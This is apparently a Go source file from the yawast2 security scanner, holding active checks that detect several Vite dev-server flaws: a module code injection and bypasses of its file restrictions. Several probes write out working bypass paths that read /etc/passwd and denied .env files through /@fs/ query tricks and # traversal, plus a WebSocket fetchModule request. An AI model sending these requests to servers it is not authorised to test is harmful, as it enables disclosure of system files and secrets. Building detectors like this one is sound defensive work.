package apps

import (
	"context"
	"encoding/base64"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ViteExternal{}) }

const ruleViteExternal = "app.vite.cve-2026-140097"

// ViteExternal checks Vite dev servers exposed to the network for
// CVE-2026-140097 (GHSA-p4f5-76q4-ffq7): the __vite-browser-external:<id>
// virtual module writes the id from the URL into the module's code without
// escaping it, so the URL injects code. Vite trusts the code it generated:
// what the injected code imports passes the server.fs check (files outside
// the project are served), and Vite evaluates parts of it on the server (to
// read new Worker and import.meta.glob arguments), which the advisory
// turns into code execution.
//
// The check proves the injection without reading a file or evaluating
// anything. A dev server's pages load <base>@vite/client; where one does,
// the check fetches that client (it must be Vite's), then the virtual
// module /@id/__vite-browser-external:<a>`<b>, twice, with new names. A
// vulnerable server writes the id into a template literal as is,
// `Module "<a>`<b>" has been externalized...`: the backtick ends the
// literal, and what follows is code. A fixed one writes it as a string
// constant, const path = "<a>`<b>", and refers to ${path}. The module is
// only returned, never run, and is fetched by the scanner alone.
//
// Measured against Vite 6.4.5 and 8.3.6 with Rolldown 1.2.16 (vulnerable),
// and 6.4.6, 8.3.7, and 8.3.6 with Rolldown 1.2.19 (fixed: Vite 8's flaw is
// in Rolldown, and 8.3.6 accepts the fixed release, so its version alone
// doesn't say).
type ViteExternal struct{}

func (ViteExternal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.vite-external",
		Name: "Vite dev server code injection (CVE-2026-140097)",
		Description: "On Vite dev servers, fetches the __vite-browser-external virtual module with a backtick in its " +
			"id and checks whether the id is written into the module's code unescaped: the flaw behind " +
			"CVE-2026-140097's file disclosure and code execution. Nothing is evaluated or read.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "node", "rce"},
		Rules:         []string{ruleViteExternal},
	}
}

// viteClient matches a page's reference to Vite's dev client, and its
// base: <script type="module" src="/base/@vite/client">, or an import of
// it.
var viteClient = regexp.MustCompile(`["']([^"'\s]*/)@vite/client["']`)

func (ViteExternal) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range viteBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		if !isViteClient(ctx, env, base) {
			continue
		}
		if f := probeViteExternal(ctx, env, base); f != nil {
			env.Emit(*f)
			return nil
		}
	}
	return nil
}

// viteBases returns the dev servers' bases the collected pages show: the
// path before @vite/client, resolved against the page.
func viteBases(env *engine.Env) []string {
	var out []string
	seen := map[string]bool{}
	for _, ex := range facts.SortedPages(env.KB) {
		// A plugin-rsc page loads its browser entry, which loads the
		// client.
		for _, m := range append(viteClient.FindAllSubmatch(ex.Body, 4), rscEntry.FindAllSubmatch(ex.Body, 1)...) {
			u, err := ex.Request.URL.Parse(string(m[1]))
			if err != nil || !strings.EqualFold(u.Host, env.Target.Host) {
				continue
			}
			u.RawQuery, u.Fragment = "", ""
			if k := u.String(); !seen[k] {
				seen[k] = true
				out = append(out, k)
			}
		}
	}
	return out
}

// viteGet fetches a module as a browser's script would, with Accept: */*:
// Vite 4's fallback answers a request that accepts text/html (the
// client's default, a page's) with index.html.
func viteGet(ctx context.Context, env *engine.Env, u string) (*httpx.Exchange, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Accept", "*/*")
	return env.HTTP.Do(req)
}

// isViteClient reports whether base serves Vite's dev client.
func isViteClient(ctx context.Context, env *engine.Env, base string) bool {
	ex, err := viteGet(ctx, env, base+"@vite/client")
	if err != nil || ex.Response.StatusCode != http.StatusOK {
		return false
	}
	b := string(ex.Body)
	return strings.Contains(b, "[vite]") && (strings.Contains(b, "createHotContext") || strings.Contains(b, "vite-hmr"))
}

// probeViteExternal fetches the virtual module twice with a backtick in
// its id, and reports the server if both times the id is written into the
// module's code unescaped.
func probeViteExternal(ctx context.Context, env *engine.Env, base string) *finding.Finding {
	var first *httpx.Exchange
	var payload string
	for range 2 {
		a, b := "yw"+strings.ToLower(inject.Letters(8)), "yw"+strings.ToLower(inject.Letters(8))
		ex, err := viteGet(ctx, env, base+"@id/__vite-browser-external:"+a+"%60"+b)
		if err != nil || ex.Response.StatusCode != http.StatusOK || !strings.Contains(string(ex.Body), `Module "`+a+"`"+b) {
			return nil
		}
		if first == nil {
			first, payload = ex, a+"`"+b
		}
	}
	ev := first.Evidence()
	ev.Payload = payload
	ev.Highlight = `Module "` + payload
	ev.Data = map[string]string{
		"module": "__vite-browser-external:" + payload,
		"shown": "the id's backtick is written into the module's template literal as is, ending it: the URL " +
			"writes code into a module Vite trusts (fixed versions write it as an escaped string)",
	}
	return &finding.Finding{RuleID: ruleViteExternal, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: base + "@id/__vite-browser-external:", Method: http.MethodGet}, Evidence: ev}
}

func init() { engine.Register(ViteFiles{}) }

const (
	ruleViteWSRead      = "app.vite.cve-2026-39363"
	ruleViteDenyRead    = "app.vite.cve-2026-39364"
	ruleViteDenyDoubled = "app.vite.cve-2023-34092"
	ruleViteRawQuery    = "app.vite.cve-2025-30208"
	ruleViteHash        = "app.vite.cve-2025-32395"
	ruleViteInline      = "app.vite.cve-2025-31125"
	ruleViteSVG         = "app.vite.cve-2025-31486"
)

// viteBase64 is a data URL's content in a module Vite serves for ?inline
// and ?init: "data:application/wasm;base64,cm9vd...".
var viteBase64 = regexp.MustCompile(`base64,([A-Za-z0-9+/=]{16,})`)

// viteAllowed is the first directory of the allow list Vite's 403 page
// names: "... outside of Vite serving allow list.<br/><br/>- /srv<br/>".
var viteAllowed = regexp.MustCompile(`allow list\.(?:<br/>|\s)*- (/[^<\s]*)`)

// viteModulePasswd is /etc/passwd's root line inside the module Vite
// serves for ?raw: export default "root:x:0:0:...".
var viteModulePasswd = regexp.MustCompile(`root:[^:"\\]*:0:0:`)

// ViteFiles checks Vite dev servers exposed to the network for two ways
// past the server.fs restrictions, without reading a file:
//
//   - CVE-2026-39363 (GHSA-p9ff-h696-f583): the HMR WebSocket's
//     vite:invoke event runs fetchModule with no server.fs check, and a
//     connection without an Origin header needs no token. The check asks
//     it for a file that doesn't exist, outside the project
//     (file:///yw<random>?raw): a vulnerable server tries to read it
//     (ENOENT, naming the path); a fixed one refuses ("fetchModule is
//     disabled in this environment").
//   - CVE-2026-39364 (GHSA-v2wj-q39q-566r): files server.fs.deny names
//     (.env, .env.*) are served with a query (?raw, ?import&raw). The check
//     sends HEAD requests, which carry no body: the plain file must be
//     refused (403: it exists, and is denied; a missing one falls through
//     to the app's page), and both queries answered with a module (200,
//     JavaScript). Nothing of the file leaves the server.
//   - CVE-2023-34092 (GHSA-353f-5xf4-qw67): the same files are served at
//     a path with a double slash (//.env). A HEAD request for it answered
//     200 with the file's type (not the app's page, which is HTML) where
//     the plain path is refused.
//   - CVE-2025-30208 (before 6.2.3, 6.1.2, 6.0.12, 5.4.15, 4.5.10): files
//     outside the project, which /@fs/ refuses, are served with ?raw??.
//   - CVE-2025-32395 (before 6.2.6, 6.1.5, 6.0.15, 5.4.18, 4.5.13): a #
//     in the request's path (which Node passes on) skips the check, so
//     /@fs/<allowed>/#/../../etc/passwd climbs out (the allowed directory
//     from the list the 403 names).
//   - CVE-2025-31125 (before 6.2.4, 6.1.3, 6.0.13, 5.4.16, 4.5.11):
//     ?import&?inline=1.wasm?init serves a file outside the project as a
//     base64 data URL.
//   - CVE-2025-31486 (before 6.2.5, 6.1.4, 6.0.14, 5.4.17, 4.5.12): the same
//     through a path with ?.svg?.wasm?init (/etc/passwd?.svg?.wasm?init).
//
// The last two can't be shown with HEAD (Vite refuses it there), so they
// read /etc/passwd, after /@fs/etc/passwd itself is refused (403).
//
// Measured against Vite 7.3.1 (39363, 39364), 6.4.1 (39363), 4.3.8
// (34092), 6.2.2 (30208, 32395, 31125, 31486), 6.2.3 (32395, 31125,
// 31486), 6.2.4 (32395, 31486), 6.2.5 (32395), and 7.3.2, 6.4.2, 4.3.9,
// and 6.2.6 (fixed).
type ViteFiles struct{}

func (ViteFiles) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.vite-files",
		Name: "Vite dev server file restrictions bypassed (CVE-2026-39363, CVE-2026-39364, CVE-2023-34092, CVE-2025-30208, CVE-2025-32395, CVE-2025-31125, CVE-2025-31486)",
		Description: "On Vite dev servers, asks the HMR WebSocket's fetchModule for a file outside the project that " +
			"doesn't exist, sends HEAD requests for denied .env files with ?raw and at //, and asks /@fs/ for " +
			"/etc/passwd with ?raw??, through a #, with ?import&?inline=1.wasm?init, and with ?.svg?.wasm?init: " +
			"whether the server.fs restrictions are skipped.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "node", "files"},
		Rules: []string{ruleViteWSRead, ruleViteDenyRead, ruleViteDenyDoubled, ruleViteRawQuery, ruleViteHash,
			ruleViteInline, ruleViteSVG},
	}
}

func (ViteFiles) Run(ctx context.Context, env *engine.Env) error {
	for _, base := range viteBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		if !isViteClient(ctx, env, base) {
			continue
		}
		if f := probeViteWS(ctx, env, base); f != nil {
			env.Emit(*f)
		}
		for _, f := range probeViteDeny(ctx, env, base) {
			env.Emit(f)
		}
		for _, f := range probeViteFS(ctx, env, base) {
			env.Emit(f)
		}
		return nil
	}
	return nil
}

// probeViteWS asks the HMR WebSocket's fetchModule for a file outside the
// project that doesn't exist.
func probeViteWS(ctx context.Context, env *engine.Env, base string) *finding.Finding {
	u, err := url.Parse(base)
	if err != nil {
		return nil
	}
	ws, hs, err := env.HTTP.WebSocket(ctx, u, httpx.WSOptions{Protocols: []string{"vite-hmr"}})
	if err != nil {
		return nil
	}
	defer ws.Close()
	missing := "/yw" + strings.ToLower(inject.Letters(12))
	id := "send:yw" + strings.ToLower(inject.Letters(6))
	msg := `{"type":"custom","event":"vite:invoke","data":{"name":"fetchModule","id":"` + id + `","data":["file://` + missing + `?raw",null,{}]}}`
	if ws.Send(msg) != nil {
		return nil
	}
	reply := "response:" + strings.TrimPrefix(id, "send:")
	var answer string
	deadline := time.Now().Add(8 * time.Second)
	for time.Now().Before(deadline) && answer == "" && !ws.Closed() {
		for _, m := range ws.Receive(ctx, time.Second, 8) {
			if !m.Sent && strings.Contains(string(m.Data), reply) {
				answer = string(m.Data)
			}
		}
	}
	// ENOENT for the very path asked: fetchModule tried to read it.
	if !strings.Contains(answer, "ENOENT") || !strings.Contains(answer, missing) {
		return nil
	}
	_ = hs
	wex := ws.Evidence() // the handshake, with the messages as its body
	ev := wex.Evidence()
	ev.Payload = msg
	ev.Highlight = "ENOENT"
	ev.Data = map[string]string{
		"asked": "file://" + missing + "?raw (doesn't exist, outside the project)",
		"shown": "fetchModule tried to read the path (ENOENT): the WebSocket reads files with no server.fs check, " +
			"and without a token for a client that sends no Origin (fixed versions refuse: fetchModule is disabled)",
	}
	return &finding.Finding{RuleID: ruleViteWSRead, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: base, Method: http.MethodGet}, Evidence: ev}
}

// viteDenied are files server.fs.deny names by default that a project's
// root often holds.
var viteDenied = []string{".env", ".env.local", ".env.development", ".env.development.local", ".env.production"}

// probeViteDeny sends HEAD requests for a denied file, plain, with
// queries, and at a doubled slash: no body, so nothing of the file is read.
func probeViteDeny(ctx context.Context, env *engine.Env, base string) []finding.Finding {
	head := func(u string) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodHead, u, nil)
		if err != nil {
			return nil
		}
		req.Header.Set("Accept", "*/*")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	module := func(ex *httpx.Exchange) bool {
		return ex != nil && ex.Response.StatusCode == http.StatusOK &&
			strings.Contains(strings.ToLower(ex.Response.Header.Get("Content-Type")), "javascript")
	}
	// The file itself, not the app's page (which a missing file gets).
	served := func(ex *httpx.Exchange) bool {
		return ex != nil && ex.Response.StatusCode == http.StatusOK &&
			!strings.Contains(strings.ToLower(ex.Response.Header.Get("Content-Type")), "html")
	}
	report := func(rule, name, payload string, ex, plain *httpx.Exchange, shown string) finding.Finding {
		ev := ex.Evidence()
		ev.Payload = payload
		ev.Highlight = "200"
		ev.Related = []finding.Exchange{plain.Exchange("The file at its own path: refused")}
		ev.Data = map[string]string{"file": name, "shown": shown + ": asked with HEAD, so its contents weren't sent"}
		return finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: ex.Request.URL.String(), Method: http.MethodHead}, Evidence: ev}
	}
	u, err := url.Parse(base)
	if err != nil {
		return nil
	}
	for _, name := range viteDenied {
		plain := head(base + name)
		if plain == nil || plain.Response.StatusCode != http.StatusForbidden {
			continue // missing (the app's page), or not denied
		}
		var out []finding.Finding
		if raw := head(base + name + "?raw"); module(raw) && module(head(base+name+"?import&raw")) {
			out = append(out, report(ruleViteDenyRead, name, name+"?raw", raw, plain,
				"the file server.fs.deny names is refused (403), but served as a module with ?raw and ?import&raw (200)"))
		}
		// The doubled slash before the file: http://host//.env.
		doubled := u.Scheme + "://" + u.Host + "/" + u.Path + name
		// The plain path once more after it, still refused: the server
		// didn't just stop denying the file.
		if ex := head(doubled); served(ex) {
			if again := head(base + name); again == nil || again.Response.StatusCode != http.StatusForbidden {
				return out
			}
			out = append(out, report(ruleViteDenyDoubled, name, "/"+u.Path+name, ex, plain,
				"the file server.fs.deny names is refused (403), but served at a path with a doubled slash (200)"))
		}
		return out
	}
	return nil
}

// probeViteFS asks /@fs/ for /etc/passwd, which it must refuse, then with
// ?raw?? (CVE-2025-30208), through a # (CVE-2025-32395), with
// ?import&?inline=1.wasm?init (CVE-2025-31125), and with ?.svg?.wasm?init
// (CVE-2025-31486).
func probeViteFS(ctx context.Context, env *engine.Env, base string) []finding.Finding {
	u, err := url.Parse(base)
	if err != nil {
		return nil
	}
	get := func(rawPath string) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, u.Scheme+"://"+u.Host+"/", nil)
		if err != nil {
			return nil
		}
		path, query, _ := strings.Cut(rawPath, "?")
		req.URL.Opaque, req.URL.RawQuery = path, query // sent as written: the # too
		req.Header.Set("Accept", "*/*")
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return nil
		}
		return ex
	}
	fs := strings.TrimSuffix(u.Path, "/") + "/@fs"
	plain := get(fs + "/etc/passwd")
	if plain == nil || plain.Response.StatusCode != http.StatusForbidden {
		return nil // not refused (or not served): nothing to bypass
	}
	// The # bypass starts in an allowed directory: the first the 403 names.
	allowed := "/yawast"
	if m := viteAllowed.FindSubmatch(plain.Body); m != nil {
		allowed = strings.TrimSuffix(string(m[1]), "/")
	}
	var out []finding.Finding
	for _, try := range []struct{ rule, path, how string }{
		{ruleViteRawQuery, fs + "/etc/passwd?raw??", "with ?raw??"},
		{ruleViteHash, fs + allowed + "/#/" + strings.Repeat("../", strings.Count(allowed, "/")+1) + "etc/passwd", "through a # in the path"},
		{ruleViteInline, fs + "/etc/passwd?import&?inline=1.wasm?init", "base64-encoded, with ?import&?inline=1.wasm?init"},
		{ruleViteSVG, strings.TrimSuffix(u.Path, "/") + "/etc/passwd?.svg?.wasm?init", "base64-encoded, with ?.svg?.wasm?init"},
	} {
		ex := get(try.path)
		if ex == nil || ex.Response.StatusCode != http.StatusOK {
			continue
		}
		m := viteModulePasswd.Find(ex.Body)
		if m == nil {
			m = passwdLine.Find(ex.Body)
		}
		if m == nil {
			if b := viteBase64.FindSubmatch(ex.Body); b != nil {
				if dec, err := base64.StdEncoding.DecodeString(string(b[1])); err == nil {
					m = passwdLine.Find(dec)
				}
			}
		}
		if m == nil {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = try.path
		ev.Highlight = string(m)
		ev.Related = []finding.Exchange{plain.Exchange("/@fs/etc/passwd itself: refused")}
		ev.Data = map[string]string{"shown": "/etc/passwd, outside the project and refused at /@fs/etc/passwd (403), was served " + try.how}
		out = append(out, finding.Finding{RuleID: try.rule, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u.Scheme + "://" + u.Host + fs + "/", Method: http.MethodGet}, Evidence: ev})
	}
	return out
}
